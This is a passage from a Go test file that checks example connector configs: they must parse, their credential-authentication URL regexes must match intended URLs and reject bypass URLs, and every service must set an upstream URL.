	for _, svc := range cfg.Services {
		if svc.Name == serviceName {
			httpCfg, err := configv2.NewHTTPConfig([]byte(svc.ConnectorConfig))
			require.NoError(t, err, "parsing HTTPConfig for service %q in %s", serviceName, filename)
			require.NotEmpty(t, httpCfg.AuthenticateURLsMatching,
				"service %q in %s must have at least one authenticateURLsMatching pattern", serviceName, filename)
			return httpCfg
		}
	}

	t.Fatalf("service %q not found in %s", serviceName, filename)
	return nil
}

func matchesAnyPattern(patterns []*regexp.Regexp, rawURL string) bool {
	for _, p := range patterns {
		if p.MatchString(rawURL) {
			return true
		}
	}
	return false
}

// TestExampleConfigs_Load verifies that every example config file parses
// without error via v2.NewConfig: YAML structure, regexp compilation, and
// upstreamURL URL validation. No network connections are made.
func TestExampleConfigs_Load(t *testing.T) {
	seen := map[string]bool{}
	for _, tc := range configRoutingCases {
		if seen[tc.file] {
			continue
		}
		seen[tc.file] = true
		tc := tc
		t.Run(tc.file, func(t *testing.T) {
			data, err := os.ReadFile(exampleConfigDir + "/" + tc.file)
			require.NoError(t, err)
			_, err = configv2.NewConfig(data)
			assert.NoError(t, err)
		})
	}
}

// TestExampleConfigs_RegexRouting asserts positive and negative routing
// behavior for every service in configRoutingCases. No network connections.
//
// Positive assertion (all configs): the pattern must match goodURL. A
// failure here means the config rejects its own legitimate traffic.
//
// Negative assertion (specific-host configs only): the pattern must NOT match
// bypassURL.
func TestExampleConfigs_RegexRouting(t *testing.T) {
	for _, tc := range configRoutingCases {
		tc := tc
		t.Run(tc.file+"/"+tc.service, func(t *testing.T) {
			httpCfg := loadExampleHTTPConfig(t, tc.file, tc.service)

			assert.True(t,
				matchesAnyPattern(httpCfg.AuthenticateURLsMatching, tc.goodURL),
				"patterns %v should match intended URL %q",
				httpCfg.AuthenticateURLsMatching, tc.goodURL,
			)

			if tc.bypassURL != "" {
				assert.False(t,
					matchesAnyPattern(httpCfg.AuthenticateURLsMatching, tc.bypassURL),
					"SECURITY: patterns %v must NOT match bypass URL %q — "+
						"fix: escape dots (\\.), use https:// prefix, anchor end with ($|/)",
					httpCfg.AuthenticateURLsMatching, tc.bypassURL,
				)
			}
		})
	}
}

// TestExampleConfigs_UpstreamURLRequired asserts that every example config
// service has upstreamURL set.
func TestExampleConfigs_UpstreamURLRequired(t *testing.T) {
	for _, tc := range configRoutingCases {
		tc := tc
		t.Run(tc.file+"/"+tc.service, func(t *testing.T) {
			httpCfg := loadExampleHTTPConfig(t, tc.file, tc.service)
			assert.NotNil(t, httpCfg.UpstreamURL,
				"Service %q in %s has no upstreamURL. "+
					"Credentials will be forwarded to any host the client specifies. "+
					"Add: upstreamURL: \"https://<canonical-upstream-host>\"",
				tc.service, tc.file,
			)
		})
	}
}
